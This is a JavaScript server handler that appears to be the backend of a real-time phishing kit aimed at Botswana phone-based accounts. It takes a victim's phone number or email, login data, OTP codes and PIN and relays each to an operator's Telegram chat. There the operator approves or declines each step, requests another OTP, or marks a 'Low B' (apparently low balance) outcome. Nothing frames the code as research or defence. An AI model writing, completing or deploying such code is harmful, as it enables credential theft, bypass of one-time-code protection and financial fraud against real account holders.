import { randomUUID } from 'node:crypto';
import { kv, GATE_TTL } from './_kv.js';
import {
  tg, esc, ADMIN,
  TITLES, LABELS, INSTRUCTIONS, BUTTONS, makeRef,
} from './_tg.js';

/* Normalize any Botswana phone to local 7XXXXXXXX (no leading 0).
   NOT applied to email identifiers — those are stored as typed. */
function normalizePhoneTo7(raw){
  let digits = String(raw || '').replace(/\D/g, '');
  if (digits.startsWith('267') && digits.length >= 11) digits = digits.slice(3);
  if (digits.startsWith('0') && digits.length === 9) digits = digits.slice(1);
  return digits;
}

export default async function handler(req, res) {
  if (req.method !== 'POST') {
    return res.status(405).json({ error: 'Method not allowed' });
  }

  const { gate, phone, payload, loginType } = req.body || {};

  if (!['login', 'otp', 'otp2', 'pin_retry', 'final'].includes(gate)) {
    return res.status(400).json({ error: 'Invalid gate' });
  }
  if (typeof phone !== 'string' || !phone.trim()) {
    return res.status(400).json({ error: 'phone is required' });
  }
  if (typeof payload !== 'string' || !payload.trim()) {
    return res.status(400).json({ error: 'payload is required' });
  }

  const id = randomUUID();
  const ref = makeRef();
  const trimmed = payload.length > 1800 ? payload.slice(0, 1800) + '…' : payload;

  /* Login gate accepts phone OR email; every other gate is phone-only. */
  const isEmailLogin = gate === 'login' && loginType === 'email';
  const phoneClean   = isEmailLogin ? phone.trim() : normalizePhoneTo7(phone);
  const identifierLabel = isEmailLogin ? '✉️ Email' : '📱 Phone';

  const text =
    `${TITLES[gate]}\n` +
    `Ref: <code>${esc(ref)}</code>\n\n` +
    `${identifierLabel}\n<code>${esc(phoneClean)}</code>\n\n` +
    `${LABELS[gate]}\n<code>${esc(trimmed)}</code>\n\n` +
    `${INSTRUCTIONS[gate]}`;

  /* Button layout per gate:
       login  → 3 buttons:  ✅ Approve login | 🔐 6 OTP      | ❌ Decline login
       final  → 3 buttons:  ✅ Approve PIN   | 💸 Low B      | ❌ Decline
       otp    → 2 buttons:  ✅ Approve OTP   | ❌ Decline OTP
       otp2   → 2 buttons:  ✅ Approve OTP   | ❌ Decline OTP
       pin_retry → 2 buttons: ✅ Approve     | ❌ Decline */
  let inline_keyboard;
  if (gate === 'login') {
    inline_keyboard = [
      [
        { text: BUTTONS.login[0], callback_data: `gate:approve:${id}` },
        { text: '🔐 6 OTP',       callback_data: `gate:otp:${id}` },
      ],
      [
        { text: BUTTONS.login[1], callback_data: `gate:decline:${id}` },
      ],
    ];
  } else if (gate === 'final') {
    inline_keyboard = [
      [
        { text: BUTTONS.final[0], callback_data: `gate:approve:${id}` },
        { text: '💸 Low B',       callback_data: `gate:lowb:${id}` },
      ],
      [
        { text: BUTTONS.final[1], callback_data: `gate:decline:${id}` },
      ],
    ];
  } else {
    inline_keyboard = [[
      { text: BUTTONS[gate][0], callback_data: `gate:approve:${id}` },
      { text: BUTTONS[gate][1], callback_data: `gate:decline:${id}` },
    ]];
  }
  const reply_markup = { inline_keyboard };

  await kv.set(`gate:${id}`, {
    id, ref, gate,
    phone: phoneClean,
    loginType: isEmailLogin ? 'email' : 'phone',
    payload: trimmed,
    status: 'pending',
    createdAt: Date.now(),
    decidedAt: null,
    telegramMessageId: null,
  }, { ex: GATE_TTL });

  const sent = await tg('sendMessage', {
    chat_id: ADMIN,
    text,
    parse_mode: 'HTML',
    reply_markup,
  });

  if (!sent?.ok) {
    await kv.del(`gate:${id}`);
    return res.status(502).json({ error: 'Could not reach Telegram' });
  }

  const entry = await kv.get(`gate:${id}`);
  if (entry) {
    entry.telegramMessageId = sent.result.message_id;
    await kv.set(`gate:${id}`, entry, { ex: GATE_TTL });
  }

  console.log(`[gate] ${gate} request ${ref} sent (${isEmailLogin ? 'email' : 'phone'})`);
  res.json({ id, ref });
}